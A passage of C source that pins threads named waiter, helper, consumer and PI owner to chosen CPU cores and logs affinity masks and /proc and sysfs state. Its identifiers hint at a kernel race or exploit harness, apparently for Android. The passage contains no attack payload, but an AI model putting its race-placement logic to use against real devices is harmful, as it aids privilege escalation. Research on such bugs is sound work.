      if (!role_tuple_available || !candidate_available) {
        pr_info("RMG_PI_WAITER_SELECT candidate=%d core_ctl_available=0 "
                "candidate_available=%d helper=%d helper_available=%d "
                "selected=0\n",
                candidate, candidate_available, helper_cpu,
                helper_available);
        continue;
      }
    }
#endif

    if (rmg_diag_pin_exact_cpu(candidate, role_name)) {
      atomic_store_explicit(&rmg_diag_pi_exact_waiter_cpu, candidate,
                            memory_order_release);
      pr_info("RMG_PI_WAITER_SELECT role=%s candidate=%d allowed=1 "
              "selected=1\n", role_name, candidate);
      return candidate;
    }

    int pin_errno = errno ? errno : EINVAL;
    pr_warning("RMG_PI_WAITER_SELECT role=%s candidate=%d allowed=1 "
               "selected=0 errno=%d; trying next big core\n",
               role_name, candidate, pin_errno);
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
    atomic_store_explicit(&route_consumer_role_cpu, -1,
                          memory_order_release);
    __atomic_store_n(&rmg_diag_pi_selected_passive_helper_cpu, -1,
                     __ATOMIC_RELEASE);
#endif
    errno = 0;
    int restore_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
    int restore_errno = restore_ret == 0 ? 0 : errno;
    if (restore_ret != 0) {
      pr_warning("RMG_PI_WAITER_SELECT restore-all failed=%d/%d\n",
                 restore_ret, restore_errno);
      return -1;
    }
    CPU_ZERO(&allowed);
    errno = 0;
    allowed_ret = sched_getaffinity(0, sizeof(allowed), &allowed);
    allowed_errno = allowed_ret == 0 ? 0 : errno;
    if (allowed_ret != 0) {
      pr_warning("RMG_PI_WAITER_SELECT refresh failed=%d/%d\n",
                 allowed_ret, allowed_errno);
      return -1;
    }
    allowed_bits = rmg_diag_strict_affinity_mask64(&allowed);
    pr_info("RMG_PI_WAITER_SELECT refresh allowed=%016llx\n",
            allowed_bits);
  }

  pr_warning("RMG_PI_WAITER_SELECT no-eligible-big-core allowed=%016llx\n",
             allowed_bits);
  return -1;
}
#endif

static void rmg_diag_record_placement_error(int error) {
  if (error <= 0)
    error = EINVAL;
  int expected = 0;
  atomic_compare_exchange_strong(&route_placement_error, &expected, error);
}

#if defined(RMG_DIAG_PI_AFFINITY_CONTEXT_TRACE) && \
    RMG_DIAG_PI_AFFINITY_CONTEXT_TRACE
static unsigned long long rmg_diag_pi_boundary_mask64(
    const cpu_set_t *mask) {
  unsigned long long bits = 0;
  for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
    if (CPU_ISSET(cpu, mask))
      bits |= 1ULL << cpu;
  }
  return bits;
}

static void rmg_diag_pi_boundary_file(const char *phase, const char *label,
                                      const char *path) {
  FILE *fp = fopen(path, "r");
  if (fp == NULL) {
    pr_info("RMG_PI_BOUNDARY_FILE phase=%s label=%s open_errno=%d\n",
            phase, label, errno);
    return;
  }

  char line[256];
  while (fgets(line, sizeof(line), fp) != NULL) {
    line[strcspn(line, "\r\n")] = '\0';
    pr_info("RMG_PI_BOUNDARY_FILE phase=%s label=%s value=%s\n",
            phase, label, line);
  }
  if (ferror(fp))
    pr_info("RMG_PI_BOUNDARY_FILE phase=%s label=%s read_errno=%d\n",
            phase, label, errno);
  fclose(fp);
}

static void rmg_diag_pi_log_boundary_context(const char *phase) {
  cpu_set_t effective;
  CPU_ZERO(&effective);
  errno = 0;
  int affinity_ret = sched_getaffinity(0, sizeof(effective), &effective);
  int affinity_errno = affinity_ret == 0 ? 0 : errno;
  unsigned long long mask = affinity_ret == 0
      ? rmg_diag_pi_boundary_mask64(&effective) : 0;
  pr_info("RMG_PI_BOUNDARY_CONTEXT phase=%s tid=%ld cpu=%d "
          "affinity=%d/%d mask=%016llx\n",
          phase, (long)syscall(SYS_gettid), sched_getcpu(), affinity_ret,
          affinity_errno, mask);

  rmg_diag_pi_boundary_file(phase, "self_cgroup", "/proc/self/cgroup");
  rmg_diag_pi_boundary_file(phase, "online_cpus",
                            "/sys/devices/system/cpu/online");
  rmg_diag_pi_boundary_file(phase, "isolated_cpus",
                            "/sys/devices/system/cpu/isolated");
  rmg_diag_pi_boundary_file(phase, "cpu4_isolate",
                            "/sys/devices/system/cpu/cpu4/isolate");
  rmg_diag_pi_boundary_file(phase, "cpu5_isolate",
                            "/sys/devices/system/cpu/cpu5/isolate");
  rmg_diag_pi_boundary_file(phase, "cpu6_isolate",
                            "/sys/devices/system/cpu/cpu6/isolate");
  rmg_diag_pi_boundary_file(phase, "cpu7_isolate",
                            "/sys/devices/system/cpu/cpu7/isolate");
  rmg_diag_pi_boundary_file(phase, "core_ctl_global_state",
                            "/sys/devices/system/cpu/cpu0/core_ctl/global_state");
  rmg_diag_pi_boundary_file(phase, "root_cpuset", "/dev/cpuset/cpus");
  rmg_diag_pi_boundary_file(phase, "top_app_cpuset",
                            "/dev/cpuset/top-app/cpus");
  rmg_diag_pi_boundary_file(phase, "foreground_cpuset",
                            "/dev/cpuset/foreground/cpus");
}
#endif

#if RMG_DIAG_PI_STRICT_PLACEMENT || RMG_PI_DYNAMIC_ROLE_PLACEMENT || \
    RMG_DIAG_CFI_POINTER_READBACK_ONLY
#if defined(RMG_DIAG_PI_AFFINITY_CONTEXT_TRACE) && \
    RMG_DIAG_PI_AFFINITY_CONTEXT_TRACE
static unsigned long long rmg_diag_pi_context_mask64(const cpu_set_t *mask) {
  unsigned long long bits = 0;
  for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
    if (CPU_ISSET(cpu, mask))
      bits |= 1ULL << cpu;
  }
  return bits;
}

static int rmg_diag_pi_context_status_line(const char *line) {
  static const char *const fields[] = {
      "Name:", "State:", "Tgid:", "Pid:", "PPid:", "Uid:", "Gid:",
      "Cpus_allowed:", "Cpus_allowed_list:", "Mems_allowed_list:", NULL};
  for (size_t i = 0; fields[i] != NULL; i++) {
    if (strncmp(line, fields[i], strlen(fields[i])) == 0)
      return 1;
  }
  return 0;
}

static void rmg_diag_pi_context_file(const char *phase, const char *label,
                                     const char *path, int status_only) {
  FILE *fp = fopen(path, "r");
  if (fp == NULL) {
    pr_warning("RMG_PI_CONTEXT_FILE phase=%s label=%s path=%s open_errno=%d\n",
               phase, label, path, errno);
    return;
  }

  char line[512];
  pr_info("RMG_PI_CONTEXT_FILE_BEGIN phase=%s label=%s\n", phase, label);
  while (fgets(line, sizeof(line), fp) != NULL) {
    if (status_only && !rmg_diag_pi_context_status_line(line))
      continue;
    line[strcspn(line, "\r\n")] = '\0';
    pr_info("RMG_PI_CONTEXT_FILE phase=%s label=%s %s\n", phase, label,
            line);
  }
  if (ferror(fp))
    pr_warning("RMG_PI_CONTEXT_FILE phase=%s label=%s path=%s read_errno=%d\n",
               phase, label, path, errno);
  fclose(fp);
  pr_info("RMG_PI_CONTEXT_FILE_END phase=%s label=%s\n", phase, label);
}

static void rmg_diag_pi_context_task(const char *phase, const char *label,
                                     pid_t tid) {
  if (tid <= 0)
    return;

  char path[64];
  int path_len = snprintf(path, sizeof(path), "/proc/%ld/status", (long)tid);
  if (path_len > 0 && (size_t)path_len < sizeof(path))
    rmg_diag_pi_context_file(phase, label, path, 1);
  path_len = snprintf(path, sizeof(path), "/proc/%ld/cgroup", (long)tid);
  if (path_len > 0 && (size_t)path_len < sizeof(path))
    rmg_diag_pi_context_file(phase, label, path, 0);

  cpu_set_t mask;
  CPU_ZERO(&mask);
  errno = 0;
  int ret = sched_getaffinity(tid, sizeof(mask), &mask);
  int saved_errno = ret == 0 ? 0 : errno;
  unsigned long long bits = ret == 0
      ? rmg_diag_pi_context_mask64(&mask) : 0;
  pr_info("RMG_PI_CONTEXT_AFFINITY phase=%s label=%s tid=%ld result=%d "
          "errno=%d mask=%016llx\n",
          phase, label, (long)tid, ret, saved_errno, bits);
}

static void rmg_diag_pi_log_affinity_context(const char *phase) {
  pid_t pid = getpid();
  pid_t ppid = getppid();
  pid_t tid = (pid_t)syscall(SYS_gettid);
  int current_cpu = sched_getcpu();
  pr_info("RMG_PI_CONTEXT_BEGIN phase=%s pid=%ld ppid=%ld tid=%ld "
          "current_cpu=%d\n",
          phase, (long)pid, (long)ppid, (long)tid, current_cpu);
  rmg_diag_pi_context_task(phase, "payload", tid);
  if (ppid > 0)
    rmg_diag_pi_context_task(phase, "parent", ppid);

  int waiter = atomic_load(&waiter_tid);
  int consumer = atomic_load(&route_consumer_tid);
  int owner = atomic_load(&pi_owner_tid);
  if (waiter > 0)
    rmg_diag_pi_context_task(phase, "waiter", (pid_t)waiter);
  if (consumer > 0)
    rmg_diag_pi_context_task(phase, "consumer", (pid_t)consumer);
  if (owner > 0)
    rmg_diag_pi_context_task(phase, "pi_owner", (pid_t)owner);

  rmg_diag_pi_context_file(phase, "online_cpus",
                           "/sys/devices/system/cpu/online", 0);
  rmg_diag_pi_context_file(phase, "isolated_cpus",
                           "/sys/devices/system/cpu/isolated", 0);
  rmg_diag_pi_context_file(phase, "cpu4_isolate",
                           "/sys/devices/system/cpu/cpu4/isolate", 0);
  rmg_diag_pi_context_file(phase, "cpu5_isolate",
                           "/sys/devices/system/cpu/cpu5/isolate", 0);
  rmg_diag_pi_context_file(phase, "cpu6_isolate",
                           "/sys/devices/system/cpu/cpu6/isolate", 0);
  rmg_diag_pi_context_file(phase, "cpu7_isolate",
                           "/sys/devices/system/cpu/cpu7/isolate", 0);
  rmg_diag_pi_context_file(phase, "core_ctl_global_state",
                           "/sys/devices/system/cpu/cpu0/core_ctl/global_state",
                           0);
  rmg_diag_pi_context_file(phase, "root_cpuset", "/dev/cpuset/cpus", 0);
  rmg_diag_pi_context_file(phase, "top_app_cpuset",
                           "/dev/cpuset/top-app/cpus", 0);
  rmg_diag_pi_context_file(phase, "foreground_cpuset",
                           "/dev/cpuset/foreground/cpus", 0);
  pr_info("RMG_PI_CONTEXT_END phase=%s\n", phase);
}
#endif

static void rmg_diag_pi_log_role_wait_isolation(int waited_ms) {
#if defined(RMG_DIAG_PI_AFFINITY_CONTEXT_TRACE) && \
    RMG_DIAG_PI_AFFINITY_CONTEXT_TRACE
  char phase[64];
  int phase_len = snprintf(phase, sizeof(phase),
                           "post-reclaim-role-wait-%dms", waited_ms);
  if (phase_len <= 0 || (size_t)phase_len >= sizeof(phase))
    return;
  rmg_diag_pi_context_file(phase, "cpu4_isolate",
                           "/sys/devices/system/cpu/cpu4/isolate", 0);
  rmg_diag_pi_context_file(phase, "cpu5_isolate",
                           "/sys/devices/system/cpu/cpu5/isolate", 0);
  rmg_diag_pi_context_file(phase, "cpu6_isolate",
                           "/sys/devices/system/cpu/cpu6/isolate", 0);
  rmg_diag_pi_context_file(phase, "cpu7_isolate",
                           "/sys/devices/system/cpu/cpu7/isolate", 0);
#else
  (void)waited_ms;
#endif
}

struct rmg_diag_role_pin_probe {
  int cpu;
  const char *role;
  int verified;
  int error;
};

static int rmg_diag_pi_select_big_roles(const cpu_set_t *allowed,
                                       int before_trigger,
                                       int *helper_cpu,
                                       int *consumer_cpu) {
#if RMG_DIAG_PI_STRICT_DYNAMIC_ROLE_PREFLIGHT
  int waiter = RMG_PI_ROLE_WAITER_CPU;
  int selected_helper = __atomic_load_n(&rmg_diag_pi_dynamic_helper_cpu,
                                         __ATOMIC_ACQUIRE);
  int selected_consumer = __atomic_load_n(&rmg_diag_pi_dynamic_consumer_cpu,
                                           __ATOMIC_ACQUIRE);
  if (waiter < 0 || waiter >= CPU_SETSIZE ||
      RMG_DIAG_COW_OBSERVER_CPU < 0 ||
      RMG_DIAG_COW_OBSERVER_CPU >= CPU_SETSIZE ||
      !CPU_ISSET(waiter, allowed) ||
      !CPU_ISSET(RMG_DIAG_COW_OBSERVER_CPU, allowed)) {
    __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu, -1, __ATOMIC_RELEASE);
    __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu, -1,
                     __ATOMIC_RELEASE);
    *helper_cpu = -1;
    *consumer_cpu = -1;
    pr_warning("RMG_PI_STRICT_DYNAMIC_ROLE_SELECT waiter=%d observer=%d "
               "allowed=%016llx valid=0\n",
               waiter, RMG_DIAG_COW_OBSERVER_CPU,
               rmg_diag_strict_affinity_mask64(allowed));
    return 0;
  }
  if (before_trigger) {
    int valid = waiter >= 0 && waiter < CPU_SETSIZE &&
        selected_helper >= 0 && selected_helper < CPU_SETSIZE &&
        selected_consumer >= 0 && selected_consumer < CPU_SETSIZE &&
        selected_helper != waiter && selected_consumer != waiter &&
        selected_helper != selected_consumer &&
        selected_helper != RMG_DIAG_COW_OBSERVER_CPU &&
        selected_consumer != RMG_DIAG_COW_OBSERVER_CPU &&
        CPU_ISSET(waiter, allowed) && CPU_ISSET(selected_helper, allowed) &&
        CPU_ISSET(selected_consumer, allowed) &&
        RMG_DIAG_COW_OBSERVER_CPU >= 0 &&
        RMG_DIAG_COW_OBSERVER_CPU < CPU_SETSIZE &&
        CPU_ISSET(RMG_DIAG_COW_OBSERVER_CPU, allowed);
    *helper_cpu = selected_helper;
    *consumer_cpu = selected_consumer;
    pr_info("RMG_PI_STRICT_DYNAMIC_ROLE_SELECT reuse=1 waiter=%d helper=%d "
            "consumer=%d observer=%d allowed=%016llx valid=%d\n",
            waiter, selected_helper, selected_consumer,
            RMG_DIAG_COW_OBSERVER_CPU,
            rmg_diag_strict_affinity_mask64(allowed), valid);
    return valid;
  }

  static const int helper_candidates[] = {
      RMG_DIAG_COW_HELPER_CPU, 4, 5, 6};
  static const int consumer_candidates[] = {
      RMG_DIAG_COW_CONSUMER_CPU, 3, 2, 1, 0};
  for (size_t i = 0;
       i < sizeof(helper_candidates) / sizeof(helper_candidates[0]); i++) {
    int candidate_helper = helper_candidates[i];
    if (candidate_helper < 0 || candidate_helper >= CPU_SETSIZE ||
        candidate_helper == waiter ||
        candidate_helper == RMG_DIAG_COW_OBSERVER_CPU ||
        !CPU_ISSET(candidate_helper, allowed))
      continue;
    for (size_t j = 0;
         j < sizeof(consumer_candidates) / sizeof(consumer_candidates[0]);
         j++) {
      int candidate_consumer = consumer_candidates[j];
      if (candidate_consumer < 0 || candidate_consumer >= CPU_SETSIZE ||
          candidate_consumer == waiter ||
          candidate_consumer == candidate_helper ||
          candidate_consumer == RMG_DIAG_COW_OBSERVER_CPU ||
          !CPU_ISSET(candidate_consumer, allowed))
        continue;
      __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu,
                       candidate_helper, __ATOMIC_RELEASE);
      __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu,
                       candidate_consumer, __ATOMIC_RELEASE);
      *helper_cpu = candidate_helper;
      *consumer_cpu = candidate_consumer;
      pr_info("RMG_PI_STRICT_DYNAMIC_ROLE_SELECT reuse=0 waiter=%d "
              "helper=%d consumer=%d observer=%d allowed=%016llx valid=1\n",
              waiter, candidate_helper, candidate_consumer,
              RMG_DIAG_COW_OBSERVER_CPU,
              rmg_diag_strict_affinity_mask64(allowed));
      return 1;
    }
  }
  __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu, -1, __ATOMIC_RELEASE);
  __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu, -1, __ATOMIC_RELEASE);
  *helper_cpu = -1;
  *consumer_cpu = -1;
  pr_warning("RMG_PI_STRICT_DYNAMIC_ROLE_SELECT reuse=0 waiter=%d "
             "helper=-1 consumer=-1 observer=%d allowed=%016llx valid=0\n",
             waiter, RMG_DIAG_COW_OBSERVER_CPU,
             rmg_diag_strict_affinity_mask64(allowed));
  return 0;
#elif RMG_PI_DYNAMIC_ROLE_PLACEMENT
  const int waiter = RMG_PI_ROUTE_WAITER_CPU;
  int selected_helper = __atomic_load_n(&rmg_diag_pi_dynamic_helper_cpu,
                                        __ATOMIC_ACQUIRE);
  int selected_consumer = __atomic_load_n(&rmg_diag_pi_dynamic_consumer_cpu,
                                          __ATOMIC_ACQUIRE);

  if (before_trigger) {
    /* The consumer is already running on its selected CPU by this point.
     * Refresh only the helper; if the consumer role disappeared, fail closed
     * rather than changing a live worker's affinity contract. */
    int consumer_tid = atomic_load_explicit(&route_consumer_tid,
                                             memory_order_acquire);
    cpu_set_t consumer_live_mask;
    CPU_ZERO(&consumer_live_mask);
    errno = 0;
    int consumer_affinity_ret = consumer_tid > 0
        ? sched_getaffinity(consumer_tid, sizeof(consumer_live_mask),
                            &consumer_live_mask)
        : -1;
    int consumer_affinity_errno = consumer_affinity_ret == 0 ? 0 :
        consumer_tid > 0 ? errno : ESRCH;
    int consumer_live_count = 0;
    if (consumer_affinity_ret == 0) {
      for (int cpu = 0; cpu < CPU_SETSIZE; cpu++)
        consumer_live_count += CPU_ISSET(cpu, &consumer_live_mask) ? 1 : 0;
    }
    int consumer_live_exact = consumer_affinity_ret == 0 &&
        consumer_live_count == 1 && selected_consumer >= 0 &&
        selected_consumer < CPU_SETSIZE &&
        CPU_ISSET(selected_consumer, &consumer_live_mask);
    if (selected_consumer < 0 || selected_consumer == waiter ||
        selected_consumer >= CPU_SETSIZE ||
        !CPU_ISSET(selected_consumer, allowed) || !consumer_live_exact) {
      pr_warning("RMG_PI_DYNAMIC_ROLE_SELECT consumer-unavailable=1 "
                 "helper=%d consumer=%d consumer_tid=%d "
                 "consumer_affinity=%d/%d consumer_mask=%016llx "
                 "allowed=%016llx valid=0\n",
                 selected_helper, selected_consumer, consumer_tid,
                 consumer_affinity_ret, consumer_affinity_errno,
                 rmg_diag_strict_affinity_mask64(&consumer_live_mask),
                 rmg_diag_strict_affinity_mask64(allowed));
      *helper_cpu = selected_helper;
      *consumer_cpu = selected_consumer;
      return 0;
    }
    if (selected_helper >= 0 && selected_helper != waiter &&
        selected_helper != selected_consumer &&
        CPU_ISSET(selected_helper, allowed)) {
      *helper_cpu = selected_helper;
      *consumer_cpu = selected_consumer;
      pr_info("RMG_PI_DYNAMIC_ROLE_SELECT reused=1 helper=%d consumer=%d "
              "allowed=%016llx valid=1\n",
              selected_helper, selected_consumer,
              rmg_diag_strict_affinity_mask64(allowed));
      return 1;
    }

    static const int helper_candidates[] = {4, 5, 6};
    for (size_t i = 0;
         i < sizeof(helper_candidates) / sizeof(helper_candidates[0]); i++) {
      int candidate_helper = helper_candidates[i];
      if (candidate_helper == waiter ||
          candidate_helper == selected_consumer ||
          !CPU_ISSET(candidate_helper, allowed))
        continue;
      __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu,
                       candidate_helper, __ATOMIC_RELEASE);
      *helper_cpu = candidate_helper;
      *consumer_cpu = selected_consumer;
      pr_info("RMG_PI_DYNAMIC_ROLE_SELECT refreshed_helper=1 "
              "old_helper=%d helper=%d consumer=%d allowed=%016llx valid=1\n",
              selected_helper, candidate_helper, selected_consumer,
              rmg_diag_strict_affinity_mask64(allowed));
      return 1;
    }
    pr_warning("RMG_PI_DYNAMIC_ROLE_SELECT helper-unavailable=1 "
               "helper=%d consumer=%d allowed=%016llx valid=0\n",
               selected_helper, selected_consumer,
               rmg_diag_strict_affinity_mask64(allowed));
    *helper_cpu = selected_helper;
    *consumer_cpu = selected_consumer;
    return 0;
  }

  if (selected_helper >= 0 && selected_consumer >= 0 &&
      selected_helper != waiter && selected_consumer != waiter &&
      selected_helper != selected_consumer &&
      CPU_ISSET(selected_helper, allowed) &&
      CPU_ISSET(selected_consumer, allowed)) {
    *helper_cpu = selected_helper;
    *consumer_cpu = selected_consumer;
    pr_info("RMG_PI_DYNAMIC_ROLE_SELECT reused=1 helper=%d consumer=%d "
            "allowed=%016llx valid=1\n",
            selected_helper, selected_consumer,
            rmg_diag_strict_affinity_mask64(allowed));
    return 1;
  }

  static const int role_pairs[][2] = {
      {RMG_PI_ROUTE_HELPER_CPU, RMG_PI_ROUTE_CONSUMER_CPU},
      {4, 6}, {5, 6}, {4, 5}, {6, 5}, {5, 4}, {6, 4},
  };
  for (size_t i = 0; i < sizeof(role_pairs) / sizeof(role_pairs[0]); i++) {
    int candidate_helper = role_pairs[i][0];
    int candidate_consumer = role_pairs[i][1];
    if (candidate_helper == waiter || candidate_consumer == waiter ||
        candidate_helper == candidate_consumer ||
        !CPU_ISSET(candidate_helper, allowed) ||
        !CPU_ISSET(candidate_consumer, allowed))
      continue;
    __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu,
                     candidate_helper, __ATOMIC_RELEASE);
    __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu,
                     candidate_consumer, __ATOMIC_RELEASE);
    *helper_cpu = candidate_helper;
    *consumer_cpu = candidate_consumer;
    pr_info("RMG_PI_DYNAMIC_ROLE_SELECT reused=0 helper=%d consumer=%d "
            "allowed=%016llx valid=1\n",
            candidate_helper, candidate_consumer,
            rmg_diag_strict_affinity_mask64(allowed));
    return 1;
  }
  *helper_cpu = -1;
  *consumer_cpu = -1;
  pr_warning("RMG_PI_DYNAMIC_ROLE_SELECT reused=0 helper=-1 consumer=-1 "
             "allowed=%016llx valid=0 need_two_distinct_cpus_from_4_6\n",
             rmg_diag_strict_affinity_mask64(allowed));
  return 0;
#elif RMG_DIAG_PI_DYNAMIC_BIG_ROLES
#if defined(RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5) && \
    RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5
  int exact_roles_allowed = CPU_ISSET(4, allowed) && CPU_ISSET(5, allowed);
  if (exact_roles_allowed) {
    __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu, 4, __ATOMIC_RELEASE);
    __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu, 5, __ATOMIC_RELEASE);
    *helper_cpu = 4;
    *consumer_cpu = 5;
    pr_info("RMG_PI_DYNAMIC_ROLE_SELECT exact-required helper=4 consumer=5 "
            "allowed=%016llx valid=1\n",
            rmg_diag_strict_affinity_mask64(allowed));
  } else {
    __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu, -1, __ATOMIC_RELEASE);
    __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu, -1, __ATOMIC_RELEASE);
    *helper_cpu = -1;
    *consumer_cpu = -1;
    pr_warning("RMG_PI_DYNAMIC_ROLE_SELECT exact-required helper=4 "
               "consumer=5 allowed=%016llx valid=0\n",
               rmg_diag_strict_affinity_mask64(allowed));
  }
  return exact_roles_allowed;
#else
  int selected_helper = __atomic_load_n(&rmg_diag_pi_dynamic_helper_cpu,
                                        __ATOMIC_ACQUIRE);
  int selected_consumer = __atomic_load_n(&rmg_diag_pi_dynamic_consumer_cpu,
                                          __ATOMIC_ACQUIRE);
  if (selected_helper >= 0 || selected_consumer >= 0) {
    if (before_trigger && selected_helper >= 0 && selected_consumer >= 0 &&
        CPU_ISSET(selected_consumer, allowed) &&
        !CPU_ISSET(selected_helper, allowed)) {
      static const int helper_candidates[] = {4, 5, 6};
      for (size_t i = 0;
           i < sizeof(helper_candidates) / sizeof(helper_candidates[0]);
           i++) {
        int candidate_helper = helper_candidates[i];
        if (candidate_helper == selected_consumer ||
            !CPU_ISSET(candidate_helper, allowed))
          continue;
        int previous_helper = selected_helper;
        __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu,
                         candidate_helper, __ATOMIC_RELEASE);
        selected_helper = candidate_helper;
        pr_info("RMG_PI_DYNAMIC_ROLE_SELECT refreshed_helper=1 old_helper=%d "
                "helper=%d consumer=%d allowed=%016llx valid=1\n",
                previous_helper, selected_helper,
                selected_consumer,
                rmg_diag_strict_affinity_mask64(allowed));
        break;
      }
    }
    *helper_cpu = selected_helper;
    *consumer_cpu = selected_consumer;
    int selected_allowed = selected_helper >= 0 && selected_consumer >= 0 &&
        selected_helper != selected_consumer &&
        CPU_ISSET(selected_helper, allowed) &&
        CPU_ISSET(selected_consumer, allowed);
    pr_info("RMG_PI_DYNAMIC_ROLE_SELECT reused=1 helper=%d consumer=%d "
            "allowed=%016llx valid=%d\n",
            selected_helper, selected_consumer,
            rmg_diag_strict_affinity_mask64(allowed), selected_allowed);
    return selected_allowed;
  }

  /* The guarded comparison build can prefer helper/consumer 6/5 to match the
   * prior successful pre-trigger placement. Every pair still passes through
   * the effective affinity-mask checks below. */
#if defined(RMG_DIAG_PI_PREFER_HELPER6_CONSUMER5) && \
    RMG_DIAG_PI_PREFER_HELPER6_CONSUMER5
  static const int role_pairs[][2] = {
      {6, 5}, {5, 6}, {4, 6}, {4, 5}, {5, 4}, {6, 4},
  };
#else
  static const int role_pairs[][2] = {
      {4, 6}, {5, 6}, {4, 5}, {6, 5}, {5, 4}, {6, 4},
  };
#endif
  for (size_t i = 0; i < sizeof(role_pairs) / sizeof(role_pairs[0]); i++) {
    int candidate_helper = role_pairs[i][0];
    int candidate_consumer = role_pairs[i][1];
    if (!CPU_ISSET(candidate_helper, allowed) ||
        !CPU_ISSET(candidate_consumer, allowed))
      continue;
    __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu,
                     candidate_consumer, __ATOMIC_RELEASE);
    __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu,
                     candidate_helper, __ATOMIC_RELEASE);
    *helper_cpu = candidate_helper;
    *consumer_cpu = candidate_consumer;
    pr_info("RMG_PI_DYNAMIC_ROLE_SELECT reused=0 helper=%d consumer=%d "
            "allowed=%016llx valid=1\n",
            candidate_helper, candidate_consumer,
            rmg_diag_strict_affinity_mask64(allowed));
    return 1;
  }

  *helper_cpu = -1;
  *consumer_cpu = -1;
  pr_warning("RMG_PI_DYNAMIC_ROLE_SELECT reused=0 helper=-1 consumer=-1 "
             "allowed=%016llx valid=0 need_two_cpus_from_4_6\n",
             rmg_diag_strict_affinity_mask64(allowed));
  return 0;
#endif
#else
  (void)allowed;
  *helper_cpu = RMG_PI_ROLE_HELPER_BASE_CPU;
  *consumer_cpu = RMG_PI_ROLE_CONSUMER_BASE_CPU;
  return 1;
#endif
}

static void *rmg_diag_role_pin_probe_thread(void *arg) {
  struct rmg_diag_role_pin_probe *probe = arg;
  errno = 0;
  probe->verified = rmg_diag_widen_and_pin_exact_cpu(probe->cpu,
                                                      probe->role);
  probe->error = probe->verified ? 0 : (errno ? errno : EINVAL);
  return NULL;
}

static int rmg_diag_pi_role_preflight(int before_trigger, const char *phase) {
#if RMG_DIAG_PI_CONTROLLER_TRACE
  long long controller_preflight_start_us = 0;
  if (before_trigger) {
    controller_preflight_start_us = rmg_diag_pi_lifecycle_now_us();
    rmg_diag_pi_controller_checkpoint("phase-enter", phase, 0,
                                      controller_preflight_start_us, 0, 0);
  }
#endif
#if defined(RMG_DIAG_PI_AFFINITY_CONTEXT_TRACE) && \
    RMG_DIAG_PI_AFFINITY_CONTEXT_TRACE
#if RMG_DIAG_PI_CONTROLLER_TRACE
  if (before_trigger)
    rmg_diag_pi_controller_checkpoint("phase-enter", "affinity-context", 0,
                                      controller_preflight_start_us, 0, 0);
#endif
  rmg_diag_pi_log_affinity_context(phase);
#if RMG_DIAG_PI_CONTROLLER_TRACE
  if (before_trigger)
    rmg_diag_pi_controller_checkpoint("phase-return", "affinity-context", 0,
                                      controller_preflight_start_us, 0, 0);
#endif
#else
  (void)phase;
#endif
  cpu_set_t inherited, all_cpus, allowed, restored;
  CPU_ZERO(&inherited);
  memset(&all_cpus, 0xff, sizeof(all_cpus));
  CPU_ZERO(&allowed);
  CPU_ZERO(&restored);

  errno = 0;
  int inherited_ret = sched_getaffinity(0, sizeof(inherited), &inherited);
  int inherited_errno = inherited_ret == 0 ? 0 : errno;
  if (inherited_ret != 0) {
    pr_warning("strict PI CPU preflight cannot read inherited mask errno=%d\n",
               inherited_errno);
#if RMG_DIAG_PI_CONTROLLER_TRACE
    if (before_trigger)
      rmg_diag_pi_controller_checkpoint("phase-return", "role-preflight", 0,
                                         controller_preflight_start_us, 0,
                                         inherited_errno);
#endif
    return 0;
  }

  errno = 0;
  int widen_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
  int widen_errno = widen_ret == 0 ? 0 : errno;
  errno = 0;
  int allowed_ret = widen_ret == 0
      ? sched_getaffinity(0, sizeof(allowed), &allowed) : -1;
  int allowed_errno = allowed_ret == 0 ? 0 :
                      widen_ret != 0 ? widen_errno : errno;
  unsigned long long inherited_bits =
      rmg_diag_strict_affinity_mask64(&inherited);
  unsigned long long allowed_bits = allowed_ret == 0
      ? rmg_diag_strict_affinity_mask64(&allowed) : 0;
  int waiter_cpu = RMG_PI_ROLE_WAITER_CPU;
#if RMG_DIAG_PI_STRICT_DYNAMIC_ROLE_PREFLIGHT
  if (!before_trigger) {
    static const int waiter_candidates[] = {CORE, CORE - 1, CORE - 2};
    waiter_cpu = -1;
    if (allowed_ret == 0) {
      for (size_t i = 0;
           i < sizeof(waiter_candidates) / sizeof(waiter_candidates[0]);
           i++) {
        int candidate = waiter_candidates[i];
        if (candidate >= 0 && candidate < CPU_SETSIZE &&
            CPU_ISSET(candidate, &allowed)) {
          waiter_cpu = candidate;
          break;
        }
      }
    }
    atomic_store_explicit(&rmg_diag_pi_selected_strict_waiter_cpu,
                          waiter_cpu, memory_order_release);
    pr_info("RMG_PI_STRICT_DYNAMIC_WAITER phase=%s selected=%d "
            "allowed=%016llx pass=%d\n",
            phase ? phase : "unknown", waiter_cpu, allowed_bits,
            waiter_cpu >= 0);
  } else {
    pr_info("RMG_PI_STRICT_DYNAMIC_WAITER phase=%s reuse=%d allowed=%016llx "
            "still_allowed=%d\n",
            phase ? phase : "unknown", waiter_cpu, allowed_bits,
            allowed_ret == 0 && waiter_cpu >= 0 &&
                waiter_cpu < CPU_SETSIZE && CPU_ISSET(waiter_cpu, &allowed));
  }
#endif
  int post_reclaim_role_wait_pass = 1;
  int post_reclaim_role_waited_ms = 0;
#if defined(RMG_DIAG_PI_POST_RECLAIM_ROLE_WAIT_MS) && \
    RMG_DIAG_PI_POST_RECLAIM_ROLE_WAIT_MS > 0
  if (!before_trigger && phase &&
      strcmp(phase, "post-reclaim-route") == 0 && allowed_ret == 0) {
